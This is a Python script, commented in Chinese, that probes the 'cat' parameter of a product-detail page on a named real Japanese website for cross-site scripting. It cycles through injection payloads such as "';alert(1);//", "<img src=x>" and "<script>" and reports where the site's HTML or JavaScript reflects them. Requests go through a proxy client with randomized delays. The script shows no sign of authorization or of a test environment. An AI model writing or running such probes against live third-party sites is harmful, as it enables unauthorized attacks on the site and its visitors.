"""验证 cat 参数在 JS 字符串上下文里的逃逸能力（最可能的真漏洞）。"""
import re
import sys
sys.path.insert(0, "/mnt/c/Heisenberg")
sys.stdout.reconfigure(encoding="utf-8")
from shield.proxy import Client

B = "https://marutaka-iryo.co.jp"
BASE = "/Form/Product/ProductDetail.aspx?shop=0&pid=B53511&bid=main&cat="

# 分阶段探测
PAYLOADS = [
    ("plain",        "ABC123"),
    ("squote",       "A'B"),
    ("squote-semi",  "A';B"),
    ("js-close",     "';alert(1);//"),
    ("js-close2",    "A'});alert(1);//"),
    ("dq",           'A"B'),
    ("tag",          "A<img src=x>B"),
    ("script",       "A<script>1</script>B"),
    ("lt-gt",        "A<>B"),
    ("backslash",    "A\\B"),
    ("newline",      "A%0aB"),
]

c = Client(rotate_every=0, min_gap=0.5, max_gap=1.1)
c.new_session()
c.get(B + "/", fetch_site="none")

def js_ctx(text: str, token: str) -> list[str]:
    out = []
    for m in re.finditer(re.escape(token), text):
        s = max(0, m.start() - 90)
        frag = re.sub(r"\s+", " ", text[s:m.end() + 90])
        out.append(frag)
    return out

for name, p in PAYLOADS:
    from urllib.parse import quote
    url = B + BASE + quote(p, safe="")
    r = c.get(url, fetch_site="same-origin", referer=B + "/")
    t = r.text
    core = p.replace("'", "").replace(";", "")[:4] or "A"
    hit = core in t
    print(f"\n=== {name:12} payload={p!r}")
    print(f"    status={r.status} bytes={len(r.body)} reflected={hit}")
    if not hit:
        continue
    # 找 JS 上下文
    for ctx in js_ctx(t, core)[:2]:
        if "'cat'" in ctx or "var " in ctx or "data:" in ctx:
            print(f"    JS: ...{ctx}...")
    # 找属性上下文
    for ctx in js_ctx(t, core)[:2]:
        if '="' in ctx:
            print(f"    ATTR: ...{ctx}...")
